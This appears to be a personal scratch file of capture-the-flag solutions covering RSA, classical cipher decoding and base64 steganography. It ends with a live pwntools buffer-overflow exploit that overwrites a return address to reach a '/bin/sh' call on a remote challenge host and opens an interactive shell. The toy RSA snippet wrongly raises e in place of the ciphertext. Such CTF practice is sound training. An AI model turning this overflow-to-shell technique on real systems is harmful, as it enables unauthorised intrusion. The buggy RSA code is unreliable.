
'''

from Crypto.Util.number import *

n1 = 63306931765261881888912008095340470978772999620205174857271016152744820165330787864800482852578992473814976781143226630412780924144266471891939661312715157811674817013479316983665960087664430205713509995750877665395721635625035356901765881750073584848176491668327836527294900831898083545883834181689919776769
n2 = 73890412251808619164803968217212494551414786402702497903464017254263780569629065810640215252722102084753519255771619560056118922616964068426636691565703046691711267156442562144139650728482437040380743352597966331370286795249123105338283013032779352474246753386108510685224781299865560425114568893879804036573
c1 = 11273036722994861938281568979042367628277071611591846129102291159440871997302324919023708593105900105417528793646809809850626919594099479505740175853342947734943586940152981298688146019253712344529086852083823837309492466840942593843720630113494974454498664328412122979195932862028821524725158358036734514252
c2 = 42478690444030101869094906005321968598060849172551382502632480617775125215522908666432583017311390935937075283150967678500354031213909256982757457592610576392121713817693171520657833496635639026791597219755461854281419207606460025156812307819350960182028395013278964809309982264879773316952047848608898562420
e = 65537

'''



'''

s = "afZ_r9VYfScOeO_UL^RWUc"
new_s = list(map(ord, s))
for j in range(1, 26):
    for i in range(len(new_s)):
        new_s[i] += i
    print(''.join(map(chr, new_s)))

'''


'''

s = "felhaagv{ewtehtehfilnakgw}"

a = b = c = d = e = f = g = ''
while s:
    a += s[0]
    if len(s) > 1:
        b += s[1]
    if len(s) > 2:
        c += s[2]
    if len(s) > 3:
        d += s[3]
    if len(s) > 4:
        e += s[4]
    if len(s) > 5:
        f += s[5]
    if len(s) > 6:
        g += s[6]
    s = s[6:]

print(''.join(a))
print(''.join(b))
print(''.join(c))
print(''.join(d))
print(''.join(e))
print(''.join(f))

print(''.join(a+b+c+d))

'''


'''
from Crypto.Util.number import *

n = 33
e = 3
c = 26

q = 11
p = 3

phi = (p - 1) * (q - 1)
d = pow(e, -1, phi)
m = pow(e, d, n)
print(m)
'''


'''

base64_c = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/"

with open(r"E:\ctf\比赛\模块_3\misc\[GXYCTF2019]gakki\flag.txt", 'r') as f:
    data_ = f.read()

strs = data_.splitlines()
bisttr = ''

for i in strs:
    if i.endswith("=="):
        temp = bin(base64_c.find(i[-3]) & 15)[2:]
        bisttr += '0' * (4 - len(temp)) + temp
    elif i.endswith("="):
        temp = bin(base64_c.find(i[-2]) & 3)[2:]
        bisttr += '0' * (2 - len(temp)) + temp

print("行数:", len(strs))

res = ''
for i in range(0, len(bisttr) - len(bisttr) % 8, 8):
    res += chr(int(bisttr[i:i+8], 2))

print(res)

'''

'''
with open(r"E:\ctf\比赛\模块_3\misc\[GXYCTF2019]gakki\flag.txt", 'r') as f:
    data_ = f.read()

cnt = {}
for c in data_:
    if not c in cnt: cnt[c] = 0
    cnt[c] += 1

new_cnt = sorted(cnt.items(), key = lambda x: x[1], reverse=True)

for i, j in new_cnt:
    print(i, end = '')
'''



from pwn import *
context(log_level = 'debug')

# action	.text	00000000004014BA	0000001A	00000008		R	.	.	.	.	.	B	.	.	.
# .text:00000000004014C2                 lea     rax, aBinSh     ; "/bin/sh"

q = remote('node5.anna.nssnode.cn', 22979)

payload = b'a' * (0x40 + 0x8) + p64(0x04014C2)
q.sendline(payload)
q.interactive()

